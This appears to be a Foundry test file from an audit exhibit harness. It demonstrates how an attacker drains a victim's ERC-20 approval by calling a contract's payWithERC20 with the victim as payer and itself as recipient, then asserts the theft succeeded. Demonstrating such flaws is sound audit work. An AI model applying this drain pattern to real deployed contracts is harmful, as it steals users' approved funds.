// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_526_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xB0B);
        address attacker = address(0xA77);

        mockToken.mint(victim, 100e18);

        vm.prank(victim);
        mockToken.approve(address(blueprint), 100e18);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1, victim, attacker);

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18 - 1, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker did not drain victim allowance");
        assertEq(mockToken.balanceOf(victim), 0, "victim funds were not transferred");
    }
}
